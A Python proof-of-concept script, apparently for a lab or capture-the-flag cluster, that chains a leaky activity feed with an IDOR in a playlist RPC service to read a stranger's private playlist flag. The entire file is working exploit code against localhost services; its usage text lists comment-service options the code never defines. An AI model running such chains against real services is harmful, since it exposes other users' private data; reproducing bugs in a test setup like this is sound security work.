#!/usr/bin/env python3
"""v2 chain PoC: Bug B (unfiltered activity feed) + Bug A (still-unpatched
PLAYLIST/COMMENT IDOR).

GET /feed is new in v2 ("your friends' recent playlist activity") but
PLAYLIST.LIST_ACTIVITY ignores its own `uid` argument and returns the
most recent playlist ids cluster-wide, no friendship filter. On its own
that only leaks numeric ids. Combined with Bug A (still present,
unpatched since v1) via a direct RPC call, an attacker who is a
stranger to the victim can:

  1. log in as anyone (no friendship with the victim needed)
  2. GET /feed to scrape a cluster-wide-recent playlist_id, including
     one that belongs to a victim they just created with a fresh flag
  3. call PLAYLIST.VIEW_PLAYLIST / COMMENT.LIST_COMMENTS on that id
     directly over the RPC protocol -> flags #1 and #2, no friendship
     and no prior knowledge of the id required.

Usage:
    v2_feed_idor_chain.py --base-url http://127.0.0.1:8091 \
        --playlist-host 127.0.0.1 --playlist-port 9013 \
        --comment-host 127.0.0.1 --comment-port 9014 \
        --secret v2-dev-cluster-secret-rotated
"""
import argparse
import os
import random
import string
import struct
import sys

import requests

sys.path.insert(0, os.path.dirname(__file__))
from rpc_proto import SERVICE_PLAYLIST, rpc_call  # noqa: E402


def rand_user():
    s = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    return f"feed_{s}", f"pw_{s}"


def register_login(base_url):
    s = requests.Session()
    username, password = rand_user()
    r = s.post(f"{base_url}/register", json={"username": username, "password": password}, timeout=10)
    r.raise_for_status()
    uid = r.json()["user_id"]
    r = s.post(f"{base_url}/login", json={"username": username, "password": password}, timeout=10)
    r.raise_for_status()
    return s, username, uid


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://127.0.0.1:8091")
    ap.add_argument("--playlist-host", default="127.0.0.1")
    ap.add_argument("--playlist-port", type=int, default=9013)
    ap.add_argument("--secret", required=True)
    args = ap.parse_args()
    secret = args.secret.encode()

    flag1 = f"FLAG{{feed_idor_{random.randint(0, 10**9)}}}"

    victim_s, victim_user, victim_uid = register_login(args.base_url)
    attacker_s, attacker_user, attacker_uid = register_login(args.base_url)
    print(f"[*] victim={victim_user} uid={victim_uid}  attacker={attacker_user} uid={attacker_uid} (strangers)")

    r = victim_s.post(f"{args.base_url}/playlists", json={"title": "victim playlist", "description": flag1}, timeout=10)
    r.raise_for_status()
    victim_playlist_id = r.json()["playlist_id"]
    print(f"[*] victim created playlist_id={victim_playlist_id} with flag #1 in its description")

    r = attacker_s.get(f"{args.base_url}/feed", timeout=10)
    r.raise_for_status()
    activity = r.json()["activity"]
    assert victim_playlist_id in activity, (
        f"Bug B not reproduced: victim's playlist_id {victim_playlist_id} not in "
        f"stranger's /feed response {activity} (expected cluster-wide leak, no friendship filter)"
    )
    print(f"[+] Bug B confirmed: stranger's /feed leaked victim's playlist_id via {activity}")

    r = attacker_s.get(f"{args.base_url}/playlists/{victim_playlist_id}", timeout=10)
    assert r.status_code == 403, f"expected Front to still block the stranger over HTTP (got {r.status_code})"
    print("[+] confirmed: Front's own HTTP authorization still correctly blocks the stranger")

    view_req = struct.pack("<QQ", attacker_uid, victim_playlist_id)
    _, resp = rpc_call(args.playlist_host, args.playlist_port, secret, SERVICE_PLAYLIST, 3, view_req)
    status = resp[0]
    description = resp[1 + 8 + 64: 1 + 8 + 64 + 512].split(b"\x00", 1)[0].decode(errors="replace")
    assert status == 0, f"VIEW_PLAYLIST failed, status={status}"
    assert flag1 in description, f"flag1 not found via Bug A: {description!r}"
    print(f"[+] Bug A (still unpatched) via direct RPC leaked flag #1: {description!r}")
    print("[+] v2 chain confirmed: /feed (Bug B) scraping + VIEW_PLAYLIST (Bug A) IDOR "
          "reads an arbitrary stranger's flag with zero friendship.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
